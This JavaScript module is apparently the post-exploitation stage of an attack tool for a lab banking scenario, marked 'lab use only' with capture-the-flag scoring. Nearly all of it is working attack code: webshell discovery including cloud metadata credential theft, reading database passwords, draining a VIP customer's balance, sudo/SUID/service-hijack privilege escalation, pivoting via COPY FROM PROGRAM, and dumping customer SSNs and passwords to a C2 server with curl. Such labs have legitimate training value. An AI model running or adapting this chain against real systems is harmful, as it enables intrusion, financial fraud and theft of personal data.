// Post-exploitation primitives, cross-OS (Linux container/VM, Windows Server).
//
// Nothing here is scenario-specific. Credentials, DB location, the
// privilege-escalation path and the flags are all discovered on the target,
// because every deployment randomizes them. State learned along the way lives
// in `loot`. Lab use only.

import { C2_URL, FLAG_RE } from "./config.js";
import { host, runCommand, runNative } from "./webshell.js";
import { sleep } from "./log.js";

export const loot = {
  appDb: null,      // { host, port, user, password }   from the app config file
  adminDb: null,    // { host, port, user, password }   from the root-only DBA file
  privesc: null,    // "sudo" | "suid" | "service" | "task"
  flags: {},        // { user, root, db }
  victim: null,     // { username, balance }
};

const b64 = (s) => Buffer.from(s, "utf8").toString("base64");

// ---- discovery ------------------------------------------------------------------

export const DISCOVERY = {
  linux: [
    ["identity", "id; hostname; cat /etc/os-release 2>/dev/null | head -2"],
    ["local users", "cut -d: -f1,3,7 /etc/passwd"],
    ["processes", "ps -ef 2>/dev/null | head -40"],
    ["network", "ip -br a 2>/dev/null; ss -tunlp 2>/dev/null | head -20"],
    ["environment", "env | sort"],
    ["sudo rights", "sudo -n -l 2>&1"],
    ["suid binaries", "find / -xdev -perm -4000 -type f 2>/dev/null | head -30"],
    ["k8s serviceaccount", "ls -la /var/run/secrets/kubernetes.io/serviceaccount/ 2>&1"],
    ["container check", "cat /proc/1/cgroup 2>&1 | head -3; grep -i capeff /proc/self/status 2>&1"],
    ["cloud metadata (IMDSv2)",
      'T=$(curl -s -m 3 -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 300"); ' +
      'echo "token: ${T:+acquired}"; curl -s -m 3 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>&1'],
    ["ssh keys", "find / -maxdepth 5 \\( -name id_rsa -o -name id_ed25519 -o -name '*.pem' \\) 2>/dev/null | head"],
  ],
  windows: [
    ["identity", "whoami /all"],
    ["system", "systeminfo | Select-Object -First 15"],
    ["local users", "Get-LocalUser | Format-Table Name,Enabled -AutoSize | Out-String"],
    ["local admins", "Get-LocalGroupMember Administrators | Out-String"],
    ["processes", "Get-Process | Sort-Object CPU -Descending | Select-Object -First 25 Name,Id | Out-String"],
    ["network", "ipconfig /all; netstat -ano | Select-String LISTENING | Select-Object -First 20"],
    ["services (non-Microsoft)", "Get-CimInstance Win32_Service | Where-Object { $_.PathName -notmatch 'Windows\\\\system32' } | Format-Table Name,StartName,State,PathName -AutoSize | Out-String -Width 250"],
    ["scheduled tasks (non-Microsoft)", "Get-ScheduledTask | Where-Object { $_.TaskPath -notlike '\\Microsoft*' } | ForEach-Object { '{0} -> {1} {2} (runs as {3})' -f $_.TaskName, $_.Actions.Execute, $_.Actions.Arguments, $_.Principal.UserId }"],
    ["program data", "Get-ChildItem C:\\ProgramData -Directory | Select-Object -ExpandProperty FullName"],
    ["cloud metadata (IMDSv2)",
      "try { $t = Invoke-RestMethod -Method PUT -Uri http://169.254.169.254/latest/api/token -Headers @{'X-aws-ec2-metadata-token-ttl-seconds'='300'} -TimeoutSec 3; " +
      "'token: acquired'; Invoke-RestMethod -Uri http://169.254.169.254/latest/meta-data/iam/security-credentials/ -Headers @{'X-aws-ec2-metadata-token'=$t} -TimeoutSec 3 } catch { $_.Exception.Message }"],
  ],
};

// ---- credential access: app config --------------------------------------------

function parseJdbc(text) {
  const url = /db\.url\s*=\s*jdbc:postgresql:\/\/([^:/\s]+)(?::(\d+))?\//.exec(text);
  const user = /db\.username\s*=\s*([^\s]+)/.exec(text);
  const pass = /db\.password\s*=\s*([^\s]+)/.exec(text);
  if (!url || !user || !pass) return null;
  return { host: url[1], port: url[2] || "5432", user: user[1], password: pass[1] };
}

/** Read the plaintext DB credentials Tomcat uses (no privilege needed). */
export async function readAppConfig() {
  const base = host.catalinaBase;
  const res = await runNative({
    linux: base
      ? `cat "${base}/conf/sirius-bank.properties"`
      : "cat $(find / -maxdepth 6 -name sirius-bank.properties 2>/dev/null | head -1)",
    windows: base
      ? `Get-Content -Raw '${base}\\conf\\sirius-bank.properties'`
      : "Get-ChildItem C:\\ -Recurse -Depth 6 -Filter sirius-bank.properties -ErrorAction SilentlyContinue | Select-Object -First 1 | Get-Content -Raw",
  });
  loot.appDb = parseJdbc(res.output);
  return { raw: res.output, creds: loot.appDb };
}

// ---- database access ------------------------------------------------------------

// Locate psql on Windows (installers put it under C:\SiriusBank, but don't
// rely on it; services do not see PATH changes made after boot).
const PS_FIND_PSQL =
  "$psql = (Get-Command psql.exe -ErrorAction SilentlyContinue).Source; " +
  "if (-not $psql) { $psql = (Get-ChildItem C:\\ -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -notin 'Windows','Users','$Recycle.Bin' } | " +
  "Get-ChildItem -Recurse -Depth 5 -Filter psql.exe -ErrorAction SilentlyContinue | Select-Object -First 1).FullName }; ";

/** Build a psql invocation for the target OS. SQL is passed base64-encoded so no quoting can break it. */
export function psqlScript(creds, sql, { csv = false } = {}) {
  const fmt = csv ? "-t -A -F, -q" : "-t -A -q";
  return {
    linux:
      `echo ${b64(sql)} | base64 -d | PGPASSWORD='${creds.password}' ` +
      `psql -h ${creds.host} -p ${creds.port} -U ${creds.user} -d siriusbank ${fmt} -v ON_ERROR_STOP=1 -f - 2>&1`,
    windows:
      PS_FIND_PSQL +
      `$env:PGPASSWORD='${creds.password}'; $t = [IO.Path]::GetTempFileName(); ` +
      `[IO.File]::WriteAllText($t, [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${b64(sql)}'))); ` +
      `& $psql -h ${creds.host} -p ${creds.port} -U ${creds.user} -d siriusbank ${fmt} -v ON_ERROR_STOP=1 -f $t 2>&1; Remove-Item $t`,
  };
}

/** Run SQL as the given DB login, through the webshell (service-account context). */
export async function dbQuery(creds, sql, opts) {
  return (await runNative(psqlScript(creds, sql, opts))).output;
}

function grabFlag(text) {
  const m = FLAG_RE.exec(text || "");
  return m ? m[0] : null;
}

/** USER FLAG: lives in the bank's own data; the app account can read it. */
export async function findUserFlag() {
  const out = await dbQuery(loot.appDb,
    "SELECT username || ' | ' || subject || ' | ' || body FROM secure_messages ORDER BY id;");
  const flag = grabFlag(out);
  if (flag) loot.flags.user = flag;
  return { output: out, flag };
}

/** Impact: move the VIP customer's whole balance out (the victim is discovered, not configured). */
export async function drainVip() {
  const who = await dbQuery(loot.appDb,
    "SELECT username || ',' || balance FROM customers WHERE is_vip ORDER BY balance DESC LIMIT 1;");
  const [username, balance] = (who.split(/\r?\n/).find((l) => l.includes(",")) || "").split(",");
  if (!username) return { ok: false, output: who };
  loot.victim = { username, balance };
  const out = await dbQuery(loot.appDb,
    `UPDATE customers SET balance = 0 WHERE username = '${username}';` +
    `INSERT INTO transactions (username, kind, amount, note) VALUES ('${username}', 'transfer', ${balance}, 'wire to external account');` +
    `SELECT username || ' balance=' || balance FROM customers WHERE username = '${username}';`);
  return { ok: true, username, stolen: balance, output: out };
}

// ---- privilege escalation -----------------------------------------------------

/** Enumerate the privilege-escalation path planted on this host. */
export async function findPrivesc() {
  if (host.os === "windows") {
    const out = (await runCommand(
      "$s = Get-CimInstance Win32_Service -Filter \"Name='SiriusBackup'\"; " +
      "if ($s) { \"service: $($s.Name) runs as $($s.StartName)\"; sc.exe sdshow SiriusBackup }; " +
      "$f = 'C:\\ProgramData\\SiriusBank\\maint\\maintenance.ps1'; " +
      "if (Test-Path $f) { \"task script: $f\"; icacls $f; Get-ScheduledTask | Where-Object { $_.Actions.Arguments -like '*maintenance.ps1*' } | ForEach-Object { \"task $($_.TaskName) runs as $($_.Principal.UserId)\" } }",
      "powershell")).output;
    loot.privesc = /service: SiriusBackup/.test(out) ? "service" : /task script/.test(out) ? "task" : null;
    return { vector: loot.privesc, output: out };
  }
  const out = (await runCommand(
    "sudo -n -l 2>&1; echo ---; ls -l /usr/local/bin/backup 2>&1; find / -xdev -perm -4000 -type f -newer /etc/hostname 2>/dev/null | head")).output;
  loot.privesc = /NOPASSWD:.*find/.test(out) ? "sudo" : /^-..s.* \/usr\/local\/bin\/backup/m.test(out) ? "suid" : null;
  return { vector: loot.privesc, output: out };
}

/**
 * Run a command as root (Linux) or SYSTEM (Windows) via the discovered path.
 *   linux   sudo -> sudo find -exec (GTFOBins)   suid -> SUID bash copy (-p keeps euid 0)
 *   windows service -> reconfigure the weak-ACL SiriusBackup service's binPath and start it
 *           task    -> append to the SYSTEM task's writable maintenance.ps1, wait for the next run
 */
export async function runPrivileged({ linux, windows }) {
  if (!loot.privesc) await findPrivesc();
  if (host.os !== "windows") {
    const enc = b64(linux);
    const cmd = loot.privesc === "sudo"
      ? `sudo -n /usr/bin/find /tmp -maxdepth 0 -exec /bin/bash -c 'echo ${enc} | base64 -d | /bin/bash' \\;`
      : `echo ${enc} | base64 -d | /usr/local/bin/backup -p`;
    return (await runCommand(cmd)).output;
  }

  const id = Math.random().toString(36).slice(2, 8);
  const payload = `C:\\ProgramData\\SiriusBank\\maint\\sb-${id}.ps1`;
  const outFile = `C:\\ProgramData\\SiriusBank\\maint\\sb-${id}.txt`;
  const script =
    `& { ${windows} } *> '${outFile}'; icacls '${outFile}' /grant 'Everyone:R' | Out-Null; Remove-Item '${payload}' -Force`;
  await runCommand(`Set-Content -Path '${payload}' -Value ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${b64(script)}')))`, "powershell");

  if (loot.privesc === "service") {
    await runCommand(
      `sc.exe config SiriusBackup binPath= "powershell.exe -NoProfile -ExecutionPolicy Bypass -File ${payload}"; sc.exe start SiriusBackup`,
      "powershell");
  } else {
    await runCommand(
      `Add-Content -Path 'C:\\ProgramData\\SiriusBank\\maint\\maintenance.ps1' -Value "if (Test-Path '${payload}') { & '${payload}' }"`,
      "powershell");
  }

  // The service runs immediately; the task fires within a minute.
  for (let i = 0; i < 50; i++) {
    await sleep(3000);
    const r = (await runCommand(`if (Test-Path '${outFile}') { Get-Content -Raw '${outFile}' }`, "powershell")).output;
    if (r) {
      await runCommand(`Remove-Item '${outFile}' -Force -ErrorAction SilentlyContinue`, "powershell");
      return r;
    }
  }
  return "(privileged command produced no output in time)";
}

/** ROOT FLAG + the DBA pivot credentials (both root/SYSTEM-only on the app server). */
export async function lootPrivileged() {
  const out = await runPrivileged({
    linux: "id; echo '--- root.txt'; cat /root/root.txt; echo '--- /root/.pgpass'; cat /root/.pgpass",
    windows:
      "whoami; '--- root.txt'; Get-Content C:\\ProgramData\\SiriusBank\\secure\\root.txt; " +
      "'--- pgpass.conf'; Get-Content C:\\ProgramData\\SiriusBank\\secure\\pgpass.conf",
  });
  const flag = grabFlag(out);
  if (flag) loot.flags.root = flag;
  // pgpass format: host:port:database:user:password
  const m = /^([^:\s]+):(\d+):[^:]+:([^:\s]+):([^\s]+?)\r?$/m.exec(out);
  if (m) loot.adminDb = { host: m[1], port: m[2], user: m[3], password: m[4] };
  return { output: out, flag, adminDb: loot.adminDb };
}

// ---- lateral movement: app server -> database server ---------------------------

/**
 * Use the DB superuser's COPY ... FROM PROGRAM to execute OS commands on the
 * database host itself (T1210 / T1059), then read the DB FLAG there.
 */
export async function pivotToDatabase() {
  const creds = loot.adminDb;
  const version = await dbQuery(creds, "SELECT version();");
  const win = /windows|mingw|visual c\+\+/i.test(version);
  const cmds = win
    ? ["whoami", "hostname", "type C:\\ProgramData\\SiriusDB\\db-flag.txt"]
    : ["id", "hostname", "cat /var/lib/postgresql/db-flag.txt"];
  const sql =
    "CREATE TEMP TABLE sb_out (line text);" +
    cmds.map((c) => `COPY sb_out FROM PROGRAM '${c.replace(/'/g, "''")}';`).join("") +
    "SELECT line FROM sb_out;";
  const out = await dbQuery(creds, sql);
  const flag = grabFlag(out);
  if (flag) loot.flags.db = flag;
  return { dbOs: win ? "windows" : "linux", version, output: out, flag };
}

// ---- collection + exfiltration -------------------------------------------------

/** Dump the customers table and send it to the C2 from the compromised server. */
export async function exfiltrateCustomers() {
  const creds = loot.adminDb || loot.appDb;
  const sql = "SELECT username,password,full_name,ssn,email,account_number,balance FROM customers ORDER BY id;";
  const { linux, windows } = psqlScript(creds, sql, { csv: true });
  const out = await runNative({
    linux: `${linux} > /tmp/.sb-loot.csv; curl -s -m 15 -X POST --data-binary @/tmp/.sb-loot.csv -H 'X-Exfil-Label: customers' ${C2_URL}/exfil; cat /tmp/.sb-loot.csv; rm -f /tmp/.sb-loot.csv`,
    windows: `$d = (& { ${windows} }) -join "\`n"; Invoke-RestMethod -Method POST -Uri '${C2_URL}/exfil' -Headers @{'X-Exfil-Label'='customers'} -Body $d -TimeoutSec 15 | Out-Null; $d`,
  });
  return { output: out };
}

// ---- scoring ---------------------------------------------------------------------

/** Submit a captured flag to the C2, which checks it against the scenario's hashes. */
export async function submitFlag(name, flag) {
  try {
    const res = await fetch(`${C2_URL}/flag`, {
      method: "POST",
      headers: { "X-Flag-Name": name, "Content-Type": "text/plain" },
      body: flag,
    });
    return (await res.text()).trim();
  } catch (e) {
    return `C2 unreachable: ${e.message}`;
  }
}
